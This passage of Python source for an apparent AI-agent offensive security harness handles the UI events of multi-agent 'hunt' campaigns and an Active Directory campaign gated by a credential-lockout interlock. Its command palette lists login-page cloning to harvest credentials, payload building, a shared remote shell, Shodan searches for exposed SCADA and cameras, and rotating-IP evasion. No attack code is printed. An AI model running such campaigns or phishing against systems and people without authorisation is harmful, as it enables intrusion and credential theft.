        *not* a coroutine, and a caller who wrapped the call in their own
        ``try/finally`` would fire it the instant the worker was scheduled —
        long before a single agent ran.
        """
        p = self.palette
        chat = self._chat_pane()
        bar = self._status_bar()
        pane = self._zim_pane()
        if chat is None or bar is None:
            return

        self.busy = True
        self._cancelled = False
        self._set_rain(False)
        self._hunt_stop = asyncio.Event()
        self._hunt_summary_queued = False
        self._hunt_tokens = (0, 0, 0.0)
        # Publish the run *before* the loop starts, not after it returns. This
        # is what `/stop-hunt` and `/summary-hunt` read, and the loop does not
        # return until the campaign is over — so publishing it at the end, as
        # this once did, left both commands looking at None for the entire hunt
        # and quietly refusing to do anything. The run object is handed to
        # run_hunt rather than built there so there is exactly one of it.
        # `kind` is resolved here rather than at the call site so the directory
        # the run is published with is the same one `run_hunt` will use. With
        # it, an AD campaign's directory carries the `ad-` prefix from the
        # moment `/stop-hunt` can first see it.
        self._hunt_run = hunt_mod.HuntRun(
            target=target,
            directory=hunt_mod.case_dir(self.cfg, target, kind))
        # Kept for the campaign's notice to the main agent, which is built from
        # the event at the end — by which point the run object is being cleared.
        self._hunt_target = target
        # And kept for `/summary-hunt` and `/findings` after the run is cleared.
        # This is the campaign the operator just ran; the newest-directory
        # heuristic is only a fallback for a session that has not run one.
        self._hunt_dir = self._hunt_run.directory

        counter = {"running": 0, "total": 0, "wave": 0, "done": 0}
        #: name -> colour, so a tool line, its prose and its result panel all
        #: agree on which agent they belong to. Ten interleaved agents are
        #: unreadable without that. Keyed by name because the result event
        #: carries the name and not the index.
        colors: dict[str, str] = {}

        # Light the loop rail's HACK node for the whole campaign. A hunt is not
        # a turn, so nothing else sets a stage for it — without this the rail
        # sat on IDLE from recon to the closing report, which reads as an idle
        # harness while ten agents are attacking the target.
        loop = self._loop_rail()
        if loop is not None:
            loop.set_hunt(wave=0)
            loop.set_stage("hacking")
        #: The live recon window, while recon is running. Held here so the
        #: worker can pop exactly the screen it pushed, and so a stop mid-recon
        #: can take it down from the `finally`.
        overlay: dict = {"screen": None}
        #: The live wave web, while a wave is running. Same lifecycle as the
        #: recon window — pushed at the wave boundary, popped at the next one —
        #: but a separate slot, because the two are never up at the same time and
        #: one being replaced must not take the other's identity with it.
        web: dict = {"screen": None}
        #: Findings carried in from an earlier campaign, held from the skip
        #: event until the first wave's web is up. There is no tracker rail
        #: before a wave starts, so seeding the pane is the only way the
        #: operator sees them — and a tracker that opened empty over a scope
        #: with twelve known bugs would read as though nothing had ever been
        #: found. Consumed once, by the first wave.
        seed: dict = {"findings": []}

        async def on_event(ev: dict) -> None:
            if self._cancelled:
                return
            etype = ev.get("type")

            if pane is not None:
                pane.note_hunt(ev)

            # The wave view sees every event that describes a wave, whether or
            # not the transcript also renders it below. Fed before the transcript
            # branches so a finding reaches the tracker in the same tick the
            # transcript prints it, rather than after the whole chain of elifs.
            #
            # ``hunt_agent_result`` and ``hunt_agent_text`` are in this list
            # because they are the half of an agent's work the panes exist to
            # show: the result is the command's actual output, and without it
            # every pane drew a command over an empty box. They were being
            # emitted, routed to the transcript, and dropped here.
            if web["screen"] is not None and etype in (
                "hunt_plan", "hunt_agent_start", "hunt_agent_tool",
                "hunt_agent_result", "hunt_agent_text", "hunt_agent_done",
                "hunt_finding", "hunt_wave_end",
            ):
                try:
                    web["screen"].note(ev)
                except Exception:
                    pass

            # Recon narrates into its own window. Every recon event is consumed
            # here and returns — nothing recon does belongs in the transcript,
            # which is where the waves go.
            if etype in ("hunt_recon_tool", "hunt_recon_text"):
                screen = overlay["screen"]
                if screen is not None:
                    try:
                        screen.note(ev)
                    except Exception:
                        pass
                return

            # The planner narrates into the wave view, which is already up and
            # has no roster to draw yet. Consumed here rather than falling
            # through: this is the wave's own thinking, not campaign output, and
            # the transcript is where the agents' work goes.
            if etype in ("hunt_plan_tool", "hunt_plan_text"):
                screen = web["screen"]
                if screen is not None:
                    try:
                        screen.note(ev)
                    except Exception:
                        pass
                return

            if etype == "hunt_recon_skipped":
                # The scope was already mapped by an earlier campaign, so no
                # recon runs and no recon window goes up. The carried findings
                # are held for the first wave's web, which is where the tracker
                # can actually show them — there is no rail up yet.
                carried = ev.get("findings") or []
                seed["findings"] = carried
                days = ev.get("age_days", 0)
                age = "today" if days == 0 else f"{days}d old"
                self._sys_line(
                    f"recon already done — reusing notes ({age}), "
                    f"planning from {len(carried)} earlier finding(s)",
                    ok=True)
                self._sys_line(f"  {ev.get('path', '')}")
                bar.set_activity("hunt: planning", busy=True)

            elif etype == "hunt_refused":
                # A wave with nothing to follow. `run_hunt` decided it, and this
                # is the one place the reason can be shown — the refusal happens
                # before recon, so there is no overlay to close and no wave to
                # unwind. Just the operator and the line telling them what to run.
                self._sys_line(f"⚠ {ev.get('message', 'refused')}", warn=True)
                bar.set_activity("idle", busy=False)

            elif etype == "hunt_recon_start":
                self._sys_line("recon — mapping the target…")
                bar.set_activity("hunt: recon", busy=True)
                # can_focus is False, so this screen never takes the keyboard
                # itself — but it does paint over the prompt, so /stop-hunt is
                # not typeable while recon runs. ctrl+c is (priority binding).
                # See WaveOverlay's docstring for the full explanation.
                try:
                    screen = ReconOverlay(ev.get("target", target), p, self.cfg)
                    overlay["screen"] = screen
                    self.push_screen(screen)
                except Exception:
                    overlay["screen"] = None

            elif etype == "hunt_recon_done":
                self._close_recon(overlay)
                text = (ev.get("text") or "").strip()
                if text:
                    chat.write_block(R.agent_line("recon", text, p.accent, p))
                # The recon notes are on disk, and the operator is told where:
                # the campaign directory accumulates them, so "save the
                # findings" has a real answer even before a wave reports.
                saved = (ev.get("saved") or "").strip()
                if saved:
                    self._sys_line(f"recon done — notes in {saved}", ok=True)
                else:
                    self._sys_line("recon done — planning wave 1", ok=True)

            elif etype == "hunt_wave_start":
                counter["wave"] = ev.get("wave", 0)
                # `size` is the concurrency cap the planner was *asked* for, not
                # the roster it returned, so it is the bar's denominator but not
                # the agent count — that only arrives with the plan, below.
                counter["total"] = ev.get("size", 0)
                counter["running"] = 0
                counter["done"] = 0
                counter["agents"] = 0
                if loop is not None:
                    loop.set_hunt(wave=counter["wave"], agents=0, done=0)
                chat.write_block(R.turn_marker(
                    self.agent.turn_count + counter["wave"], p))
                chat.write_block(R.user_prompt_block(
                    f"⚑ wave {counter['wave']} · {counter['total']} agents", p))
                # The web goes up with the wave. It is pushed before the plan
                # arrives, so the screen is already up and painting when the
                # roster lands — pushing on the plan instead would leave the
                # first agents' starts arriving at a screen that is not there.
                self._open_wave(web, target, counter["wave"], counter["total"])
                # Seed the tracker with what earlier campaigns confirmed, so the
                # rail opens showing the whole picture rather than filling in
                # only as this campaign reports. Consumed once — later waves
                # already have their own tracker state.
                if seed["findings"]:
                    screen = web["screen"]
                    if screen is not None:
                        try:
                            for f in seed["findings"]:
                                screen.note({"type": "hunt_finding",
                                             "finding": f})
                        except Exception:
                            pass
                    seed["findings"] = []

            elif etype == "hunt_plan":
                if ev.get("fell_back"):
                    self._sys_line(
                        "planner reply unreadable — using the fixed vector matrix",
                        warn=True)
                    # Show what it actually said. Without this the operator
                    # cannot tell a prose-wrapped reply from an empty turn from
                    # a prompt that needs rewriting.
                    raw = (ev.get("raw") or "").strip()
                    if raw:
                        head = raw[:400] + ("…" if len(raw) > 400 else "")
                        chat.write_block(R.agent_line("planner", head, p.amber, p))
                    else:
                        self._sys_line("  (the planner returned nothing)", warn=True)
                if ev.get("summary"):
                    self._sys_line(ev["summary"])
                # The roster is the only place the real agent count appears.
                counter["agents"] = len(ev.get("workers") or [])
                if loop is not None:
                    loop.set_hunt(wave=counter["wave"],
                                  agents=counter["agents"], done=0)
                names = ", ".join(w["name"] for w in ev.get("workers") or [])
                if names:
                    self._sys_line(f"launching {len(ev['workers'])} — {names}", ok=True)

            elif etype == "hunt_agent_start":
                counter["running"] += 1
                color = agent_color(ev.get("index", 0), p)
                colors[ev.get("name", "")] = color
                if loop is not None:
                    loop.set_hunt(wave=counter["wave"],
                                  agents=counter["agents"],
                                  done=counter["done"])
                brief = ev.get("brief", "")
                if len(brief) > 96:
                    brief = brief[:95] + "…"
                chat.write_block(R.agent_event_line(
                    ev["name"], color, "▸", brief, p))
                bar.set_activity(
                    f"hunt w{counter['wave']} {counter['running']}/{counter['total']}",
                    busy=True)

            elif etype == "hunt_agent_tool":
                chat.write_block(R.agent_event_line(
                    ev["name"], colors.get(ev.get("name", ""), p.dim),
                    ev.get("tool", "?"),
                    tools_mod.summarise_call(
                        ev.get("tool", ""), ev.get("args") or {}, self.cfg), p))

            elif etype == "hunt_agent_text":
                # The worker's own reasoning. Dropped before, which meant the
                # transcript showed commands with no explanation of why they
                # were run.
                chat.write_block(R.agent_line(
                    ev["name"], ev.get("text", ""), p.dim, p))

            elif etype == "hunt_agent_result":
                # The other half of the call above: what the command actually
                # returned. Rendered as the same panel a normal turn uses, so
                # the operator sees the real command and the real response.
                if ev.get("blocked"):
                    chat.write_block(R.blocked_block(ev.get("output", ""), p))
                else:
                    chat.write_block(R.hunt_tool_panel(
                        ev.get("tool", "?"), ev.get("args") or {},
                        ev.get("output", ""), p,
                        agent=ev.get("name", ""),
                        color=colors.get(ev.get("name", ""), ""),
                        is_error=not ev.get("ok"),
                        meta=ev.get("meta") or {}))

            elif etype == "hunt_agent_done":
                counter["running"] = max(0, counter["running"] - 1)
                counter["done"] += 1
                if loop is not None:
                    loop.set_hunt(wave=counter["wave"],
                                  agents=counter["agents"],
                                  done=counter["done"])
                if not ev.get("ok"):
                    self._sys_line(
                        f"  {ev['name']} failed — {ev.get('error', 'unknown')}",
                        warn=True)

            elif etype == "hunt_finding":
                f = ev.get("finding") or {}
                sev = str(f.get("severity") or "info").upper()
                chat.write_block(R.agent_event_line(
                    f.get("agent", "?"), p.accent,
                    "◆" if ev.get("saved") else "·",
                    f"[{sev}] {f.get('title', '')}"
                    + (f"  ·  saved" if ev.get("saved") else ""),
                    p, ok=bool(ev.get("saved"))))
                # Keep the tracker in step with the transcript. It reads the
                # run's own list, so a finding the tracker already had is not
                # added twice.
                self._refresh_findings()

            elif etype == "hunt_wave_end":
                # The wave is over, so the web comes down and the transcript —
                # which has the whole wave's tool output in it — is readable
                # again. Popped here rather than at the next wave start so the
                # operator gets the transcript back while the planner thinks.
                self._close_wave(web)
                # Every agent has reported, so `done` is already the roster
                # size. Leave it — forcing it to the concurrency cap would show
                # a wave that planned three agents as 10/10.
                if loop is not None:
                    loop.set_hunt(wave=counter["wave"],
                                  agents=counter["agents"],
                                  done=counter["done"])
                self._hunt_tokens = (
                    self._hunt_tokens[0] + (ev.get("input") or 0),
                    self._hunt_tokens[1] + (ev.get("output") or 0),
                    self._hunt_tokens[2] + (ev.get("cost") or 0.0),
                )
                self._sys_line(
                    f"wave {ev['wave']} done — {ev['ok']}/{ev['agents']} ok, "
                    f"{ev['found']} finding(s)  ·  ${ev['cost']:.4f}",
                    ok=True)

            elif etype == "hunt_summary_done":
                chat.write_block(R.agent_line("summary", ev.get("text", ""), p.accent, p))
                self._sys_line(f"report archived: {ev.get('path')}", ok=True)

            elif etype == "hunt_end":
                self._sys_line(
                    f"hunt ended — {ev['wave']} wave(s), {ev['findings']} finding(s), "
                    f"{ev['saved']} report(s) in {ev['directory']}",
                    ok=True)
                self._register_hunt(ev)
                # The campaign is over; if the tracker is open it becomes a
                # record of the run rather than a live view.
                if self._findings_panel is not None:
                    self._findings_panel.live = False
                    self._refresh_findings()

        spinner = asyncio.create_task(self._verb_spinner())

        try:
            await hunt_mod.run_hunt(
                self.cfg, target,
                on_event=on_event,
                agent_factory=self._team_agent_factory,
                stop=self._hunt_stop,
                summary_flag=lambda: self._hunt_summary_queued,
                run=self._hunt_run,
                fresh=fresh,
                wave_number=wave_number,
                loop=loop,
                kind=kind,
            )
            # A summary asked for but never delivered — the hunt was stopped
            # between the request and a wave boundary. Offer it now rather than
            # silently dropping it.
            if self._hunt_summary_queued:
                self._hunt_summary_queued = False
                self._sys_line("summary was queued but never ran — use /summary-hunt")
        except asyncio.CancelledError:
            raise
        except Exception as e:  # noqa: BLE001
            chat.write_block(R.error_block(
                f"hunt failed: {type(e).__name__}: {e}", p))
        finally:
            spinner.cancel()
            # A stop or a crash during recon must not leave the window up over
            # a dead campaign — and the same for a wave stopped mid-flight, so
            # both overlays come down here.
            self._close_recon(overlay)
            self._close_wave(web)
            self.busy = False
            self._hunt_run = None
            chat.clear_stream()
            chat.card_finish()
            self._stream_buf = ""
            bar.set_activity("idle", busy=False)
            bar.input_tokens = self.agent.session_input_tokens + self._hunt_tokens[0]
            bar.output_tokens = self.agent.session_output_tokens + self._hunt_tokens[1]
            bar.cost = self.agent.session_cost + self._hunt_tokens[2]
            bar.turns = self.agent.turn_count
            bar.model = self.cfg.display_model
            bar.render_bar()
            # Hand the rail back to the main agent. Three separate calls
            # because each owns one thing: set_hunt drops the campaign
            # counters, set_stage clears HACK, and _sync_rails pushes the
            # session totals back in. Nothing else does the second one — the
            # stage is set by the turn runner, and the hunt is not a turn, so
            # without it the rail stayed lit on HACK after the campaign ended.
            if loop is not None:
                loop.set_hunt(None)
                loop.set_stage("idle")
            self._sync_rails()
            # A campaign's spend is real spend. The bar above adds
            # `_hunt_tokens` in, but until this call the ledger never saw it —
            # so a hunt that burned millions of tokens left `/usage` looking
            # like nothing had happened. Recorded here, in the finally, so a
            # campaign that crashed or was stopped still banks what it spent.
            self._record_extra_usage(self._hunt_tokens, "hunt")
            self._set_rain(self.rain_on and not any(
                other.busy for other in self.book))
            self.query_one("#input", Input).focus()
            # Last, and inside the finally, so it runs on a campaign that
            # crashed exactly as it does on one that finished. The callback owns
            # its own exceptions: a reporting seam that took the app down over a
            # formatting error would be worse than the silence it replaced.
            if on_finish is not None:
                try:
                    on_finish()
                except Exception:  # noqa: BLE001
                    pass

    def _run_ad(self, domain: str, *, probes, fresh: bool = False,
                wave_number: int | None = None,
                lockout: int = ad_mod.DEFAULT_LOCKOUT,
                armed: bool = False) -> None:
        """`/ad` — build the doctrine, then run the campaign engine on it.

        A thin wrapper over ``_run_hunt``, and deliberately so: recon, the wave
        web, the tracker rail, the stop flag and the closing report are the
        engine's. What `/ad` adds is the interlock and one extra sink.

        The sink is the reason this is a method rather than three lines at the
        call site. ``on_refuse`` is called from *inside* the tool hook — that is
        to say, on the campaign's own coroutine, at the moment a command was
        refused, before the agent is handed the refusal text. It can therefore
        write the line to the transcript the instant the breaker trips, rather
        than the operator inferring it from a wave that went quiet. It writes
        straight to the ChatPane rather than through a message, which is safe
        here for the same reason the whole ``on_event`` sink is: this runs on
        the app's own task, and every other writer to that pane does too.

        **A fresh ``ad_kind()`` per campaign, never the module-level
        ``AD_KIND``.** The interlock holds a throttle and an attempt counter,
        and those belong to one run: a shared kind would carry the first
        campaign's spent budget into the second and refuse it early.
        """
        p = self.palette
        chat = self._chat_pane()

        # The breaker's own state, read back for the closing line. Held here
        # rather than on the app because it is this campaign's, and a second
        # `/ad` must start from zero.
        spent = {"n": 0, "tripped": False, "lockout": lockout, "limit": max(1, lockout - 1)}

        def on_refuse(verdict, command: str) -> None:
            """The interlock refused a command. Say so, in the transcript.

            The agent is about to be handed the same refusal as a tool error
            and will adapt, so this is for the *operator*: a refusal is the
            interlock doing its job, and it must be visible at the moment it
            happens. Ten agents interleave, and a wave that quietly stopped
            trying would otherwise be indistinguishable from one that finished.
            """
            if verdict.destructive:
                head = "write refused"
            else:
                head = "credential attempt refused"
            t = Text()
            t.append("  ⛔ ", style=f"bold {p.red}")
            t.append(f"{head} — ", style=f"bold {p.red}")
            t.append(f"{verdict.reason}\n", style=p.amber)
            t.append("     ", style=p.dim)
            t.append(command.strip()[:160], style=p.dim)
            t.append("\n", style=p.dim)
            chat.write_block(t)

        def report_refusal(verdict, command: str) -> None:
            """Record it for the closing line, then say it."""
            if not verdict.destructive:
                spent["n"] += 1
            on_refuse(verdict, command)

        kind = ad_mod.ad_kind(
            lockout=lockout, armed=armed, probes=probes,
            on_refuse=report_refusal,
        )

        def on_finish() -> None:
            """The campaign is over — say what the interlock did.

            Including "nothing", because a run that never touched the budget is
            a fact worth stating: it is the difference between an
            unauthenticated sweep and a campaign that spent its four attempts.
            """
            if spent["n"] == 0:
                self._sys_line(
                    f"interlock: no credential attempt was refused — the "
                    f"budget of {spent['limit']} went unspent", ok=True)
            else:
                self._sys_line(
                    f"interlock: {spent['n']} credential command(s) refused "
                    f"against a lockout of {spent['lockout']}", warn=True)

        self._run_hunt(domain, fresh=fresh, wave_number=wave_number,
                       kind=kind, on_finish=on_finish)

    def _register_hunt(self, ev: dict) -> None:
        """Tell the main agent a campaign just finished, and where it landed.

        A hunt runs on its own Agent instances, so the main agent sees none of
        it. Without this, "save the findings" reached an agent with no idea a
        hunt had happened — and it answered "nothing found" over a directory
        full of evidence. The campaign directory and its counts go into the main
        agent's context so the next turn already knows, whether or not the model
        thinks to call ``hunt_findings``.
        """
        directory = ev.get("directory") or ""
        if not directory:
            return
        findings = ev.get("findings", 0)
        # Named from the campaign's own doctrine rather than hardcoded: the main
        # agent is told what was run, and an AD campaign described as
        # `/bug-hunt` would have it look in the wrong directory.
        command = ev.get("command") or "bug-hunt"
        summary = (
            f"[hunt] A /{command} campaign just ended against {self._hunt_target or 'the target'}.\n"
            f"directory: {directory}\n"
            f"waves: {ev.get('wave', 0)} · findings: {findings} · "
            f"reports saved: {ev.get('saved', 0)}\n"
            "Everything the campaign recorded — the findings, the recon notes "
            "and each wave's plan — is in that directory. Use the hunt_findings "
            "tool, or read_file on a path under it, before saying nothing was "
            "found."
        )
        try:
            self.agent.notice(summary)
        except Exception:  # noqa: BLE001
            pass

    def _open_wave(self, slot: dict, target: str, wave: int, size: int) -> None:
        """Raise the wave web for a new wave, replacing any that is still up.

        Replacing rather than refusing matters for a two-wave campaign: the
        previous web is popped at its own wave_end, but a stop or an error can
        skip that, and pushing on top would leave two webs stacked with the
        older one swallowing the events meant for the newer.
        """
        self._close_wave(slot)
        try:
            screen = WaveOverlay(target, self.palette, wave=wave, size=size)
            slot["screen"] = screen
            self.push_screen(screen)
        except Exception:
            slot["screen"] = None

    def _close_wave(self, slot: dict) -> None:
        """Take the wave web down, if it is still up.

        Same identity-checked removal as ``_close_recon``, and for the same
        reasons — see ``_drop_screen``. A blind ``pop_screen()`` would dismiss
        whatever the operator opened on top, and a wave that ends in the tick it
        started is popped the moment it is on top rather than a tick later, when
        the next wave's web may already have been pushed above it.
        """
        screen = slot.get("screen")
        slot["screen"] = None
        if screen is None:
            return
        self._drop_screen(screen)

    def _close_recon(self, overlay: dict) -> None:
        """Take the recon window down, if it is still up.

        Popped by identity rather than with a bare ``pop_screen()``: between the
        push and this call the operator can open the command palette or hit a
        permission modal, and a blind pop would dismiss *that* instead — leaving
        the recon window stranded over the shell. Idempotent, because both the
        recon-done event and the worker's ``finally`` call it.
        """
        screen = overlay.get("screen")
        overlay["screen"] = None
        if screen is None:
            return
        self._drop_screen(screen)

    def _drop_screen(self, screen, tries: int = 3) -> None:
        """Remove *screen* from the stack, wherever it sits.

        Popped the moment it is on top, even if it has not mounted. This used to
        defer a tick, on the theory that popping an unmounted screen tore the
        widget tree down ahead of the queued Mount message — but Textual 8.2.8
        pops it cleanly (``ReconOverlay.on_mount`` keeps its ``NoMatches`` guard
        for the general case), and the deferral cost far more than it bought: the
        callback re-checks ``self.screen is screen`` when it finally runs, and by
        then ``hunt_wave_start`` has pushed the wave web on top, so the check
        fails and recon is left on the stack for the whole campaign — with a
        fresh wave web stacked above it every wave.

        When it is genuinely not on top, the retry is bounded and identity
        checked, because whatever is above it — a permission modal, the command
        palette — is transient and will go on its own. A blind ``pop_screen()``
        would dismiss that instead, which is the fault this exists to avoid.
        """
        try:
            if screen not in self.screen_stack:
                return
            if self.screen is screen:
                self.pop_screen()
            elif tries > 0:
                self.call_after_refresh(self._drop_screen, screen, tries - 1)
        except Exception:
            pass

    def _drain_peer_inbox(self) -> str:
        """Unread pane messages, formatted for the start of the next turn."""
        from .. import panes as _panes

        session = _panes.current_session()
        me = _panes.current_agent()
        if not session or not me:
            return ""
        root = _panes.mailbox_root(self.cfg.state_dir, session)
        _panes.register(root, me)
        msgs = _panes.drain(root, me)
        if not msgs:
            return ""
        return ("[messages from other ZimZilla panes]\n"
                + _panes.format_messages(msgs))

    def _team_agent_factory(self, cfg: Config, **kw) -> Agent:
        """Build a team Agent. The seam tests replace to stub the model.

        Every worker gets its own Agent and its own Config copy — see
        zimzilla/team.py for why sharing one would clobber the scope guard.
        """
        return Agent(cfg, permission_handler=self.request_permission, **kw)

    # ---- command palette --------------------------------------------------
    def action_palette(self) -> None:
        """Ctrl+K: every action, fuzzy-searchable."""
        if self.busy:
            self._sys_line("harness is busy — Ctrl+C to interrupt", warn=True)
            return
        self.push_screen(CommandPalette(self._palette_entries(), self.palette),
                         self._palette_done)

    def _palette_entries(self) -> list[PaletteEntry]:
        """Build the action list. Each entry closes over what it needs."""
        entries: list[PaletteEntry] = []

        # Commands — derived from the same table _handle_command dispatches on,
        # so the palette cannot drift out of sync with the slash commands.
        commands = [
            ("/help", "command reference", "help"),
            ("/mode", "switch mode", "mode"),
            ("/model", "show or switch the model", "model"),
            ("/cost", "session token and cost breakdown", "cost"),
            ("/scope", "scope guard status", "scope"),
            ("/rain", "toggle the matrix rain", "rain"),
            ("/think", "show the model's reasoning", "think"),
            ("/voice", "spoken launch greeting and turn recaps", "voice"),
            ("/discord-rpc", "show ZimZilla on your Discord profile", "discord-rpc"),
            ("/effort", "raise or lower how hard the model thinks", "effort"),
            ("/skills", "installed skills — pin, disable, inspect", "skills"),
            ("/theme", "switch palette", "theme"),
            ("/zim-source", "upstream sources and status", "zim-source"),
            ("/zim-tokenharbour", "switch upstream to TokenHarbour", "zim-tokenharbour"),
            ("/zim-openrouter", "switch upstream to OpenRouter", "zim-openrouter"),
            ("/zim-unorouter", "switch upstream to UnoRouter", "zim-unorouter"),
            ("/zim-respan", "switch upstream to Respan — free models only",
             "zim-respan"),
            ("/zim-numes", "switch upstream to Numes — free models only",
             "zim-numes"),
            ("/zim-crownllm", "switch upstream to CrowLLM — free models only",
             "zim-crownllm"),
            ("/zim-kenari", "switch upstream to Kenari — free models only",
             "zim-kenari"),
            ("/zim-aihubmix", "switch upstream to AIHubMix", "zim-aihubmix"),
            ("/zim-beatapi", "switch upstream to BeatAPI", "zim-beatapi"),
            ("/zim-iteracompute", "switch upstream to IteraCompute", "zim-iteracompute"),
            ("/zim-infronai", "switch upstream to InfronAI", "zim-infronai"),
            ("/zim-antseed", "switch upstream to AntSeed", "zim-antseed"),
            ("/antseed-models", "AntSeed's free models, and the peer to pin",
             "antseed-models"),
            ("/tokenharbour-api-setup", "store your TokenHarbour API key",
             "tokenharbour-api-setup"),
            ("/tokenharbour-models", "fetch the live catalog; show what is free",
             "tokenharbour-models"),
            ("/openrouter-api-setup", "store your OpenRouter API key",
             "openrouter-api-setup"),
            ("/unorouter-api-setup", "store your UnoRouter API key",
             "unorouter-api-setup"),
            ("/unorouter-models", "the live free catalog — what is free and usable",
             "unorouter-models"),
            ("/respan-api-setup", "store your Respan API key", "respan-api-setup"),
            ("/respan-models", "the free Respan catalogue", "respan-models"),
            ("/numes-api-setup", "store your Numes API key", "numes-api-setup"),
            ("/numes-models", "the free Numes catalogue", "numes-models"),
            ("/crownllm-api-key", "store your CrowLLM key", "crownllm-api-key"),
            ("/crownllm-models", "the free CrowLLM catalogue", "crownllm-models"),
            ("/kenari-api-setup", "store your Kenari key", "kenari-api-setup"),
            ("/kenari-models", "the free Kenari catalogue", "kenari-models"),
            ("/zim-dashpacket", "switch upstream to Packet.ai Token Factory",
             "zim-dashpacket"),
            ("/dashpacket-api-setup", "store your Packet.ai key",
             "dashpacket-api-setup"),
            ("/dashpacket-models", "the Packet.ai catalogue", "dashpacket-models"),
            ("/zim-sybil", "switch upstream to Sybil (direct, free until January 1)",
             "zim-sybil"),
            ("/sybil-api-setup", "store your Sybil API key",
             "sybil-api-setup"),
            ("/sybil-models", "the live catalog — every model, free during the preview",
             "sybil-models"),
            ("/zim-nousai", "switch upstream to Nousai (direct, free models)",
             "zim-nousai"),
            ("/zim-prismrouter", "switch upstream to PrismRouter (direct, "
             "all models free)", "zim-prismrouter"),
            ("/prismrouter-api-setup", "store your PrismRouter API key",
             "prismrouter-api-setup"),
            ("/prismrouter-models", "the live catalog — every model, all free",
             "prismrouter-models"),
            ("/nousai-api-setup", "store your Nousai API key",
             "nousai-api-setup"),
            ("/nousai-models", "the live catalog — free models, Discord check-in",
             "nousai-models"),
            ("/aihubmix-api-setup", "store your AIHubMix API key",
             "aihubmix-api-setup"),
            ("/aihubmix-models", "the live free catalog — what is free and usable",
             "aihubmix-models"),
            ("/beatapi-api-setup", "store your BeatAPI API key",
             "beatapi-api-setup"),
            ("/beatapi-models", "the live free catalog — what is free and usable",
             "beatapi-models"),
            ("/zim-coarena", "switch upstream to Coarena (free Model API)",
             "zim-coarena"),
            ("/coarena-api-setup", "store your Coarena API key",
             "coarena-api-setup"),
            ("/coarena-models", "the live free catalog — what is free and usable",
             "coarena-models"),
            ("/zim-moonmath", "switch upstream to Zro (MoonMath.ai)", "zim-moonmath"),
            ("/moonmath-api-setup", "store your Zro (MoonMath.ai) API key",
             "moonmath-api-setup"),
            ("/moonmath-models", "the Free plan's models — what is free and usable",
             "moonmath-models"),
            ("/iteracompute-api-setup", "store your IteraCompute API key",
             "iteracompute-api-setup"),
            ("/iteracompute-models", "the live free catalog — what is free and usable",
             "iteracompute-models"),
            ("/infronai-api-setup", "store your InfronAI API key",
             "infronai-api-setup"),
            ("/infronai-models", "the live free catalog — what is free and usable",
             "infronai-models"),
            ("/zim-nvidia", "switch upstream to NVIDIA NIM", "zim-nvidia"),
            ("/nvidia-api-setup", "store your NVIDIA API key (free dev tier)",
             "nvidia-api-setup"),
            ("/nvidia-models", "the live catalog — what this harness can drive",
             "nvidia-models"),
            ("/zim-inferx", "switch upstream to InferX (direct, tenant key)",
             "zim-inferx"),
            ("/inferx-api-setup", "store your InferX API key",
             "inferx-api-setup"),
            ("/inferx-models", "the live catalog — what this harness can drive",
             "inferx-models"),
            ("/zim-inferbase", "switch upstream to Inferbase (direct, free price band)",
             "zim-inferbase"),
            ("/zim-gemini", "switch upstream to Google Gemini (direct, free AI Studio tier)",
             "zim-gemini"),
            ("/inferbase-api-setup", "store your Inferbase API key",
             "inferbase-api-setup"),
            ("/inferbase-models", "the live catalog — every model, priced, free band first",
             "inferbase-models"),
            ("/zim-deepseek", "talk DeepSeek on wandb.ai inference — fast and free (operator key)",
             "zim-deepseek"),
            ("/zim-wanbd", "talk wandb.ai inference with your own key",
             "zim-wanbd"),
            ("/models", "free models of an upstream — /models [source]", "models"),
            ("/ldxhub-api-setup", "store your LDXHub API key",
             "ldxhub-api-setup"),
            ("/ldxhub-models", "LDXHub models/engines — pick the default per service",
             "ldxhub-models"),
            ("/new-session", "open another conversation beside this one",
             "new-session"),
            ("/sessions", "the open sessions, and what each is doing", "sessions"),
            ("/session", "switch to a session by number or name", "session"),
            ("/rename-session", "name the session you are in", "rename-session"),
            ("/close-session", "close a session", "close-session"),
            ("/panes", "re-open this session under tmux", "panes"),
            ("/zim-opencode", "open opencode behind a fresh rotating IP",
             "zim-opencode"),
            ("/save", "write the session to disk", "save"),
            ("/load", "restore a saved session", "load"),
            ("/compact", "summarise history to free context", "compact"),
            ("/limits", "context window, round caps and timeouts", "limits"),
            ("/mcp", "connect MCP servers — their tools join the tool set", "mcp"),
            ("/connect", "generate an MCP bridge for an app — Kdenlive, desktop apps",
             "connect"),
            ("/rce", "the shared remote shell — toggle the pane, or list sessions",
             "rce"),
            ("/team", "fan the task out across parallel agents", "team"),
            ("/see", "open a page in a real browser — screenshots, video, comments",
             "see"),
            ("/osint", "open-source recon on a target", "osint"),
            ("/osint-tree", "re-show a finished recon as a result tree", "osint"),
            ("/leadgen", "local leads: passive audit + outreach drafts",
             "leadgen"),
            ("/shodan-api-setup", "store your Shodan API key", "shodan-api-setup"),
            ("/shodan-cam-search", "exposed IP cameras, then analyse the result",
             "shodan-cam-search"),
            ("/shodan-scada-search", "exposed ICS / SCADA", "shodan-scada-search"),
            ("/shodan-db-search", "exposed databases", "shodan-db-search"),
            ("/shodan-rdp-search", "exposed RDP and VNC", "shodan-rdp-search"),
            ("/shodan-router-search", "exposed routers, firewalls and VPNs",
             "shodan-router-search"),
            ("/shodan-vuln-search", "hosts with a known CVE", "shodan-vuln-search"),
            ("/shodan-search", "any Shodan query, then analyse", "shodan-search"),
            ("/phish", "clone a login page and harvest creds", "phish"),
            ("/image-gen", "generate an image from a prompt", "image-gen"),
            ("/payload", "build a payload for a file extension", "payload"),
            ("/bug-hunt", "recon, then one wave of 10 agents", "bug-hunt"),
            ("/ad", "Active Directory campaign — gated and interlocked", "ad"),
            ("/crack", "crack hashes offline — CPU only, budgeted", "crack"),
            ("/clip", "find the best moments in a video and cut them", "clip"),
            ("/stop-hunt", "end a running hunt", "stop-hunt"),
            ("/summary-hunt", "the hunt report — what each wave did", "summary-hunt"),
            ("/report-bug-hunt", "evidence-only report, every wave", "report-bug-hunt"),
            ("/findings", "the hunt finding tracker", "findings"),
            ("/clear", "wipe transcript and history", "clear"),
            ("/exit", "leave the harness", "exit"),
        ]
        for title, hint, key in commands:
            entries.append(PaletteEntry(
                key=f"cmd:{key}", title=title, hint=hint, group="command",
                run=(lambda k=key: self._handle_command("/" + k)),
            ))

        # Modes.
        for name, spec in MODES.items():
            entries.append(PaletteEntry(
                key=f"mode:{name}", title=f"mode {name}",
                hint=spec["blurb"], group="mode",
                run=(lambda n=name: self._set_mode(n)),
            ))

        # Themes. The curated ones plus the common colours — `/theme` takes any
        # colour at all, so this is a shortcut rather than the whole list.
